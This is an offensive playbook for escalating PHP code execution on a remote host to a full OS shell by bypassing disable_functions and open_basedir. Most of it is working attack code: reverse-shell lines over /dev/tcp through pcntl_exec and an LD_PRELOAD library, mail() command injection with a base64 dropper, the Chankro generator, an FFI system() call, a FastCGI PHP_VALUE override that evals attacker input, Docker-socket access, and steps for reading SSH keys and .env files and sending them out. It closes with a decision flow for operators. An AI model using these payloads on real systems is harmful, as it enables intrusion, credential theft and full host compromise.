# PHP Field Playbook — Command Execution Under `disable_functions` and `open_basedir`

**Scope:** executed PHP code on a remote host (webshell, LFI/RFI, deserialization gadget, file-upload). All techniques below require *some* level of PHP code execution already; they escalate it to shell/OS access.

## Reconnaissance: establish the restrictions

**When to use:** immediately after gaining PHP execution, before attempting any bypass. Determines which technique family applies.

1. Capture the directive values from `phpinfo()` output — `disable_functions`, `open_basedir`, `allow_url_fopen`, `allow_url_include`, `enable_dl`, `safe_mode`, `disable_classes`, `expose_php`.
2. Locate the active INI files (php.ini path plus any scanned `conf.d` directory) — the scanned dir is commonly `/etc/php/7.x/*/conf.d/`.
3. Enumerate loaded extensions and their `.so` paths (`phpinfo()` → "Additional Modules", `get_cfg_var('extension_dir')`).
4. Record the PHP version exactly. Version gates every technique below.
5. Confirm the process user and its writable directories (`get_current_user()`, `getcwd()`, `sys_get_temp_dir()`).

Probe what is actually callable (each returns `false`/warning when blocked or absent):

```
var_dump(function_exists('exec'), function_exists('system'), function_exists('shell_exec'),
         function_exists('passthru'), function_exists('popen'), function_exists('proc_open'),
         function_exists('pcntl_exec'), function_exists('dl'), function_exists('mail'),
         function_exists('mb_send_mail'), function_exists('FFI'), function_exists('putenv'),
         function_exists('ini_set'));
```

## Direct command execution

**When to use:** one or more of `exec`/`system`/`shell_exec`/`passthru`/`popen`/`proc_open` is present in `disable_functions` (or is simply absent from the list).

1. Call the first available function; differences are only in return semantics.

```
echo exec("uname -a");
echo passthru("uname -a");
echo system("uname -a");
echo shell_exec("uname -a");
echo `uname -a`
```

2. For a piped process with larger output, use `popen` with a read handle:

```
echo fread(popen("/bin/ls /", "r"), 4096);
```

3. For argument control (no shell metacharacter injection), use `proc_open`:

```
proc_close(proc_open("uname -a",array(),$something));
```

4. If output is suppressed, redirect to a file inside the writable tree and read it back:

```
system("uname -a > /tmp/o.txt"); echo file_get_contents('/tmp/o.txt');
```

**Note:** `exec`/`system` return only the last output line; `shell_exec` returns the full stdout; `passthru`/`system` stream directly to the client.

## pcntl_exec command execution

**When to use:** `disable_functions` blocks the usual exec family, but the `pcntl` extension is loaded (`extension_dir` contains `pcntl.so`) and `pcntl_exec` itself is not disabled. Unix-only.

1. Confirm prerequisites: `function_exists('pcntl_exec')` is `true` and `pcntl` appears in `phpinfo()` extensions list.
2. Pass the target program as the first argument and **all** arguments as an **array** in the second. Passing a string second argument is invalid.
3. Remember `pcntl_exec` *replaces* the current PHP process — it creates no child process and returns nothing. Command output goes straight to the response/worker streams.
4. Use it for reverse shells or one-shot commands:

```
pcntl_exec("/bin/bash", ["-c", "bash -i >& /dev/tcp/127.0.0.1/4444 0>&1"]);
```

5. Minimal local execution variant (arguments as array):

```
pcntl_exec("/bin/ls", ["-l", "/var/tmp"]);
```

**Caveat:** it kills the PHP worker handling the request. Use only where a worker restart is acceptable.

## `mail()` / `mb_send_mail()` command injection

**When to use:** `mail` (or `mb_send_mail` / `imap_mail`) is callable and `putenv` is not restricted. PHP's mail transport invokes `sendmail`, which accepts extra command-line options — so the 5th parameter (`additional_parameters`) can inject a flag such as `-H "exec ..."`.

1. Write a helper script that persists command output to a file, because injected command stdout is not returned to the request.
2. Base64-encode the helper and drop it to disk via `file_put_contents` (path must be writable and inside `open_basedir`).
3. Invoke `mail()` with the injected option, then read the output file.

```
file_put_contents('/www/readflag.sh', base64_decode('IyEvYmluL3NoCi9yZWFkZmxhZyA+IC90bXAvZmxhZy50eHQKCg==')); chmod('/www/readflag.sh', 0777); mail('', '', '', '', '-H \"exec /www/readflag.sh\"'); echo file_get_contents('/tmp/flag.txt');
```

4. If `mail` is disabled but `mb_send_mail` is present (requires the `php-mbstring` module), substitute `mb_send_mail($to,$subject,$message,$headers,$params)` with the same `-H "exec ..."` injection in `$params`.
5. Variant if `sendmail` is not the transport: `mail('', '', '', '', '-X /var/www/html/out.txt')` writes the full session to a file — useful to confirm delivery.

**Preconditions:** `mail`/`mb_send_mail` not in `disable_functions`; `sendmail` binary present and reachable by the PHP user.

## LD_PRELOAD bypass

**When to use:** a function that spawns an external binary is available (`mail`, `mb_send_mail`, `imap_mail`, `libvirt_connect`, `gnupg_init`, `new imagick()`), `putenv` works, and `LD_PRELOAD` is not stripped from the child environment.

1. Compile a shared library whose `getuid()` override unsets `LD_PRELOAD` and spawns a shell. Compile with `gcc -shared -fPIC -o lib.so lib.c`.
2. Base64 the `.so` and write it to a writable path via `file_put_contents`.
3. Set the environment and trigger the binary-spawning function. `putenv('LD_PRELOAD=/tmp/lib.so')` must be effective in the child.
4. Trigger via `mail()` (the classic path), or via the alternative module functions listed above.

Library source:

```
#include
#include
#include
#include

uid_t getuid(void){
unsetenv("LD_PRELOAD");
system("bash -c \"sh -i >& /dev/tcp/127.0.0.1/1234 0>&1\"");
return 1;
}
```

**Module requirements:** `mb_send_mail` → `php-mbstring`; `imap_mail` → `php-imap`; `libvirt_connect` → `php-libvirt-php`; `gnupg_init` → `php-gnupg`; `imagick` → `php-imagick`.

**Pitfall:** if the child is statically linked or the environment is sanitized, `LD_PRELOAD` is ignored — no callback fires.

## Chankro (automated mail + LD_PRELOAD chain)

**When to use:** you want a ready-to-upload shell; `mail` and `putenv` are both available. Chankro writes the preload library and payload to disk, then uses `mail()` to execute.

1. Create the payload script and have it persist output:

```
#!/bin/sh
whoami > /tmp/chankro_shell.out
```

2. Generate the 64-bit PHP exploit:

```
python2 chankro.py --arch 64 --input shell.sh --path /tmp --output bicho.php
```

3. Upload `bicho.php` to the target (any writable web directory) and request it.
4. Read the output at `/tmp/chankro_shell.out`.

**Preconditions:** `mail` and `putenv` must not appear in `disable_functions`; the upload directory must be writable and reachable.

## Automatic bypass discovery

**When to use:** the `disable_functions` list is long and unknown which alternative remains; you want a fast answer before hand-testing.

1. Run the dfunc bypass enumerator against the target and have it report which function is usable:

```
dfunc-bypasser
```

2. Use the multi-technique shell that tries the commented families in order:

```
shell.php
```

3. Interpret the result: the tool prints the first working function; wrap that call in your own payload.

**Preconditions:** Python toolchain for dfunc-bypasser; the target must allow the outbound callback the tool needs.

## FFI (Foreign Function Interface)

**When to use:** `ffi.enable=true` (or a preloaded FFI scope is exposed) and `FFI::cdef`/`FFI::load` are reachable. FFI calls native library symbols directly, defeating any function-name blocklist.

1. Check `function_exists('FFI')` and `ini_get('ffi.enable')`.
2. Declare the needed prototypes and call the symbol.

```
$ffi = FFI::cdef("int system(const char *command);");
$ffi->system("id");
```

3. If `ffi.enable` is `preload`, only classes registered in `opcache.preload` are usable — look for an exposed preload scope before assuming FFI is dead.

**Precondition (hard):** default `ffi.enable=preload` means **web requests cannot use FFI**; it only works when `ffi.enable=true` or a preloaded scope leaks into the request.

## `dl()` dynamic extension loading

**When to use:** `enable_dl=On` and `dl` is not in `disable_functions`; you want to load a module that exposes a command-execution path (e.g. `pcntl.so`, `ffi.so`, `imagick`).

1. Verify `ini_get('enable_dl')` is `On` and `function_exists('dl')` is `true`.
2. Locate the extension directory and confirm the target `.so` exists (`get_cfg_var('extension_dir')`).
3. Load it:

```
dl('pcntl.so');
```

4. Confirm the new symbols are callable, then proceed with the matching technique above.

**Preconditions:** `enable_dl=On` (many distributions ship `Off` in `php.ini` and `On` only for the CLI SAPI); `dl` must not be in `disable_functions`; the extension must be ABI-compatible with the running PHP build.

## FastCGI / PHP-FPM full `open_basedir` bypass

**When to use:** the host runs PHP-FPM and you can talk to its Unix socket. Overriding per-directory INI via `PHP_VALUE` resets `open_basedir` for the request.

1. Locate the FPM socket. Common paths: `/var/run/php-fpm.sock`, `/run/php/php7.x-fpm.sock`, `/var/run/php-fpm/www.sock`, `/tmp/php-fpm.sock`. Use the directory-listing technique below or `ps aux | grep fpm` / `ss -lx` if shell access exists.
2. Build the FastCGI request with the required CGI params plus `PHP_VALUE` overriding `open_basedir` and enabling `auto_prepend_file`:

```
$php_value = "allow_url_include = On\nopen_basedir = /\nauto_prepend_file = php://input";
```

3. Full parameter set (note `PHP_VALUE` must be sent; `SCRIPT_FILENAME` must point at a real, existing script on the target):

```
$params = array(
'GATEWAY_INTERFACE' => 'FastCGI/1.0',
'REQUEST_METHOD' => 'POST',
'SCRIPT_FILENAME' => $filepath,
'SCRIPT_NAME' => $req,
'QUERY_STRING' => 'command='.$_REQUEST['cmd'],
'REQUEST_URI' => $uri,
'DOCUMENT_URI' => $req,
#'DOCUMENT_ROOT' => '/',
'PHP_VALUE' => $php_value,
'SERVER_SOFTWARE' => '80sec/wofeiwo',
'REMOTE_ADDR' => '127.0.0.1',
'REMOTE_PORT' => '9985',
'SERVER_ADDR' => '127.0.0.1',
'SERVER_PORT' => '80',
'SERVER_NAME' => 'localhost',
'SERVER_PROTOCOL' => 'HTTP/1.1',
'CONTENT_LENGTH' => strlen($code)
);
```

4. Send the request with a complete FastCGI client implementation (`FCGIClient` class providing `buildPacket`/`buildNvpair`/`request`), using `stream_socket_client()` against the Unix socket path, then read `STDOUT`/`STDERR` records until `END_REQUEST`.
5. Put your PHP code in the STDIN body so `auto_prepend_file = php://input` evaluates it. The typical driver pattern is:

```
echo $client->request($params, $code)."\n";
```

6. Issue the request, e.g. `http://vulnerable.com:1337/l.php?cmd=echo file_get_contents('/etc/passwd');` — the `cmd` parameter is `eval()`'d, so arbitrary PHP runs under the overridden `open_basedir`.

**Preconditions:** PHP-FPM listening on a reachable Unix socket; `PHP_VALUE` (or `PHP_ADMIN_VALUE`) accepted by the pool — some pools set `php_admin_value[open_basedir]`, which **cannot** be overridden from the request; `SCRIPT_FILENAME` must exist or FPM returns an error.

**Important limit:** `PHP_VALUE` cannot override `disable_functions` — that directive is only honored from an INI file, so `disable_functions` bypasses still need the techniques above. `open_basedir` **can** be reset this way.

## `open_basedir` bypass — Unix-domain sockets

**When to use:** `open_basedir` blocks path reads, but the socket path lies outside the allowed tree, and `stream_socket_client` is not disabled. Socket reachability is independent of `open_basedir`.

1. Confirm `stream_socket_client` is callable and check for mounted sockets (Docker Engine, containerd, PHP-FPM).
2. Speak HTTP over the socket directly:

```
$fp = stream_socket_client('unix:///var/run/docker.sock', $errno, $errstr, 5);
fwrite($fp, "GET /info HTTP/1.1\r\nHost: localhost\r\n\r\n");
echo stream_get_contents($fp);
```

3. A successful `/info` response confirms Docker Engine API access; from there follow the Docker runtime API workflow for further actions.
4. Alternatively target the PHP-FPM socket and apply the FastCGI technique above — that path yields full `open_basedir` removal.

**Preconditions:** OS-level permission on the socket (usually root or `docker` group); socket path outside the `open_basedir` tree. Socket access does **not** imply authorization for every API endpoint — verify with a read-only endpoint first.

## `open_basedir` bypass — runtime relative-path (PHP ≤ 8.2)

**When to use:** PHP 8.2 or earlier, `open_basedir` is non-empty, `chdir()` and `ini_set()` are functional, and a directory inside the allowed tree is writable. Older releases may accept a relative `open_basedir` entry that validates inside the tree but resolves outside it after the working directory changes.

1. **Append** the new entry to the existing base — never replace it, or the directive will be rejected.
2. Move the working directory into the writable sub-directory inside the allowed tree.
3. Apply the relative entry, then verify:

```
echo ini_get('open_basedir');
```

4. **Verify by reading out of tree** — the directive string alone is not proof. Attempt a read of a file outside the allowed tree and treat success as the real signal:

```
$base = ini_get('open_basedir');
$sub  = '/tmp/w';              // writable dir inside the allowed tree
@mkdir($sub, 0777, true);
chdir($sub);
$r = @ini_set('open_basedir', $base . ':../../../../../../');
var_dump($r, ini_get('open_basedir'));
var_dump(@file_get_contents('/etc/passwd'));   // out-of-tree read = success
```

5. If `ini_set()` returns `false` or the out-of-tree read still fails, abandon this technique — the build is patched.

**Preconditions:** PHP ≤ 8.2 (PHP 8.3+ rejects `..` components in runtime `open_basedir` changes, so this does not work there), functional `chdir()`/`ini_set()`, a writable directory inside the allowed tree.

## `open_basedir` bypass — `glob://` protocol enumeration

**When to use:** `open_basedir` blocks directory listing, but the `glob://` stream wrapper resolves paths itself. Useful to locate the FPM socket or `/etc` contents by name only.

1. Instantiate `DirectoryIterator` over a `glob://` URI with a wildcard that matches one path component.
2. Iterate, collect the paths, sort, and print.

```
class MyIterator implements Iterator {
    private $it;
    private $file_list = array();
    public function __toString() { return "MyIteratorClass"; }
    public function __construct($path) {
        $this->it = new DirectoryIterator($path);
    }
    public function rewind() { $this->it->rewind(); }
    public function valid() { return $this->it->valid(); }
    public function current() { return $this->it->current(); }
    public function key() { return $this->it->key(); }
    public function next() { $this->it->next(); }
}
$it = new MyIterator("glob:///v??/run/.*");
foreach($it as $f) {
    $file_list[] = $f->__toString();
}
sort($file_list);
foreach($file_list as $f){
    echo "{$f}\n";
}
```

5. Adapt the wildcard: `/v??/run/.*` finds `/var/run/*` and `/usr/run/*`; `/e??/*` lists `/etc/*`; `/v??/run/*.sock` targets PHP-FPM sockets specifically.

**Limit:** the `glob://` wrapper yields **names only** — it does not read file contents. Use it to locate the socket, then pivot to the FastCGI technique.

## Apache `mod_cgi` + `.htaccess` handler execution

**When to use:** the target runs Apache with `mod_cgi` enabled, the web root is writable, and `.htaccess` overrides (`AllowOverride` including `FileInfo`/`Options`) are honored.

1. Confirm the web directory is writable and `.htaccess` is honored (`phpinfo()` or by uploading a test file).
2. Write a `.htaccess` that maps a handler to a script outside PHP:

```
AddType application/x-httpd-cgi .cgi
```

3. Write the CGI script with a shebang (must be executable, `chmod 0755`):

```
#!/bin/sh
echo "Content-Type: text/plain"
echo
id
```

4. Request the `.cgi` file. It runs as an external program — no PHP `disable_functions` applies.
5. Clean up (`.htaccess` and script) after use.

**Preconditions:** `mod_cgi` loaded, `AllowOverride` permits the directives, CGI execution enabled (`Options +ExecCGI`).

## "Bypass" by using PHP capabilities directly

**When to use:** command execution is fully blocked and no bypass applies. PHP itself can still read/write files, list directories, change permissions, create FIFOs, and talk to databases — enough to find credentials and pivot.

1. Read sensitive files directly (SSH keys, `.env`, config, wp-config, cloud credentials):

```
echo @file_get_contents('/home/<user>/.ssh/id_rsa');
echo @file_get_contents('/var/www/html/.env');
```

2. Enumerate the filesystem with `scandir`/`glob`/`DirectoryIterator` (subject to `open_basedir`).
3. Query local databases directly with PDO/mysqli if credentials or socket access exist.
4. Create a FIFO and have a co-operating process write into it:

```
posix_mkfifo('/tmp/p', 0666);
```

5. Exfiltrate over the network with `fsockopen`/`pfsockopen`/`stream_socket_client` to an external listener — no shell needed.
6. Automate the file/enumeration operations with a limited webshell (`phpwebshelllimited`) when you need a UI over the same primitives.

## Callback / callable-argument sinks

**When to use:** the code-execution functions are disabled but some function you can call takes a callback or callable string — turning a benign API into an arbitrary function call.

1. Enumerate which sinks exist on the target: `function_exists()` for each name below.
2. Exploit one whose callback argument you control — the callback receives attacker-selected arguments in some cases.
3. Use a low-impact callable such as `phpinfo` when you only need the function to run for its side effect (information disclosure).

Callback positions (function => index of the callback argument):

```
'ob_start' => 0,
'array_diff_uassoc' => -1,
'array_diff_ukey' => -1,
'array_filter' => 1,
'array_intersect_uassoc' => -1,
'array_intersect_ukey' => -1,
'array_map' => 0,
'array_reduce' => 1,
'array_udiff_assoc' => -1,
'array_udiff_uassoc' => array(-1, -2),
'array_udiff' => -1,
'array_uintersect_assoc' => -1,
'array_uintersect_uassoc' => array(-1, -2),
'array_uintersect' => -1,
'array_walk_recursive' => 1,
'array_walk' => 1,
'assert_options' => 1,
'uasort' => 1,
'uksort' => 1,
'usort' => 1,
'preg_replace_callback' => 1,
'spl_autoload_register' => 0,
'iterator_apply' => 1,
'call_user_func' => 0,
'call_user_func_array' => 0,
'register_shutdown_function' => 0,
'register_tick_function' => 0,
'set_error_handler' => 0,
'set_exception_handler' => 0,
'session_set_save_handler' => array(0, 1, 2, 3, 4, 5),
'sqlite_create_aggregate' => array(2, 3),
'sqlite_create_function' => 2,
```

## PHP code execution without `eval`

**When to use:** arbitrary PHP is being injected as a string and you need to reach the interpreter, or you want to invoke an arbitrary function by name from user input.

1. Direct dynamic call — call any function by name with attacker-supplied args:

```
$_GET['func_name']($_GET['argument']);
```

2. Reflection — invoke a function whose name is not a valid identifier:

```
$func = new ReflectionFunction($_GET['func_name']);
$func->invoke();
// or
$func->invokeArgs(array());
```

3. `include` / `require` variants for LFI/RFI chaining: `include()`, `include_once()`, `require()`, `require_once()`.
4. Serialization — reach `__destruct`/`__wakeup` gadgets that end in code execution (unserialize of attacker data).
5. **Legacy-only sinks** (do not rely on): `preg_replace('/.*/e', ...)` — the `/e` modifier was **removed in PHP 7.0**; `create_function()` — **removed in PHP 8.0**; `assert()` with a string argument — string evaluation **removed in PHP 8.0**.

## Version- and module-gated bypass catalogue

**When to use:** you know the exact PHP build and want the technique matching that version.

1. Identify the build (`phpversion()`, `PHP_VERSION`) and OS (`PHP_OS`).
2. Apply the entry matching the range:

| Target | Prerequisite / note |
|---|---|
| PHP 5.\* | exploitable with minor changes to existing PoCs |
| PHP 7.0 – 8.0 | applicable to all builds in that range (per the collection's author claim) |
| PHP 7.0 – 7.4 (Unix) | Unix-only variant |
| PHP 7.0 – 8.0 (Unix) | Unix-only |
| `pcntl_exec` | PHP 4 ≥ 4.2 and PHP 5, plus `pcntl` extension loaded |
| Imagick 3.3.0 | PHP ≥ 5.4, `php-imagick` module |
| PHP 5.x Shellsock | `socket`/`fsockopen` available, `disable_functions` not blocking |
| PHP 5.2.4 ionCube | ionCube loader present |
| PHP 5.2.4/5.2.5 cURL | `allow_url_fopen`/`curl` present |
| PHP 5.2.3 Win32 std | Windows build with `proc_open`/std redirection |
| FFI | `ffi.enable=true` (or preloaded scope exposed) |
| Perl extension safe_mode bypass | `php-perl` module |

3. Treat "all versions" as the collection author's contemporaneous claim — always validate against the live build before relying on a PoC.

## Information-disclosure functions

**When to use:** you need to characterize the environment, or you have no execution but can influence these calls. Exposed `phpinfo()` is high value: configuration, paths, extensions, environment.

```
phpinfo
posix_mkfifo
posix_getlogin
posix_ttyname
getenv
get_current_user
proc_get_status
get_cfg_var
disk_free_space
disk_total_space
diskfreespace
getcwd
getlastmo
getmygid
getmyinode
getmypid
getmyuid
```

Priority order for reconnaissance: `phpinfo()` → `get_cfg_var()` → `getenv()` → `get_current_user()` → `posix_getlogin()` → `proc_get_status()`.

## Filesystem function sinks

**When to use:** you need to map attacker-controlled input to file paths, or you want a catalogue of read/write primitives for building a chain. These become vulnerabilities when attacker data reaches the path/URL argument.

**Read from filesystem** (disclosure, if the path is attacker-controlled):

```
file_exists
file_get_contents
file
fileatime
filectime
filegroup
fileinode
filemtime
fileowner
fileperms
filesize
filetype
glob
is_dir
is_executable
is_file
is_link
is_readable
is_uploaded_file
is_writable
is_writeable
linkinfo
lstat
parse_ini_file
pathinfo
readfile
readlink
realpath
stat
gzfile
readgzfile
getimagesize
imagecreatefromgif
imagecreatefromjpeg
imagecreatefrompng
imagecreatefromwbmp
imagecreatefromxbm
imagecreatefromxpm
ftp_put
ftp_nb_put
exif_read_data
read_exif_data
exif_thumbnail
exif_imagetype
hash_file
hash_hmac_file
hash_update_file
md5_file
sha1_file
highlight_file
show_source
php_strip_whitespace
get_meta_tags
```

**Write to filesystem** (persistence, overwrite, privilege escalation):

```
chgrp
chmod
chown
copy
file_put_contents
lchgrp
lchown
link
mkdir
move_uploaded_file
rename
rmdir
symlink
tempnam
touch
unlink
imagepng
imagewbmp
image2wbmp
imagejpeg
imagexbm
imagegif
imagegd
imagegd2
iptcembed
ftp_get
ftp_nb_get
scandir
```

**Open handlers** (read/write primitives, incl. URL wrappers when `allow_url_fopen=On`):

```
fopen
tmpfile
bzopen
gzopen
SplFileObject->__construct
```

**Critical chain to test:** with `allow_url_fopen=On`, a URL is a valid "source path". `copy($_GET['s'], $_GET['d'])` then fetches remote content and writes it to an attacker-chosen destination — classic SSRF + webshell drop.

**Other primitives worth knowing:**

```
extract          // variable injection (register_globals-style)
parse_str        // behaves like extract() with one argument
putenv
ini_set
mail             // CRLF injection in the 3rd parameter
header           // script keeps executing after header(); only a die() stops it
proc_nice
proc_terminate
proc_close
pfsockopen
fsockopen
apache_child_terminate
posix_kill
posix_mkfifo
posix_setpgid
posix_setsid
posix_setuid
```

## Operator decision flow

1. `disable_functions` empty or a common exec function present → **Direct command execution**.
2. Exec family blocked but `pcntl` loaded → **pcntl_exec**.
3. `mail`/`mb_send_mail` present → **mail injection** or **LD_PRELOAD** (prefer LD_PRELOAD for a shell).
4. `putenv` + any binary-spawning module → **LD_PRELOAD**; automate with **Chankro**.
5. `enable_dl=On` → **dl()** then re-evaluate (load `pcntl.so`, `ffi.so`).
6. `ffi.enable=true` → **FFI**.
7. Only `open_basedir` is the obstacle → **FastCGI** (full reset), **Unix socket** (Docker/other daemons), **relative-path trick** (PHP ≤ 8.2), **glob://** for enumeration.
8. Nothing works → **PHP capability pivots**: read keys/config, dump databases, FIFO + co-operating process, outbound sockets, CGI via `.htaccess`.
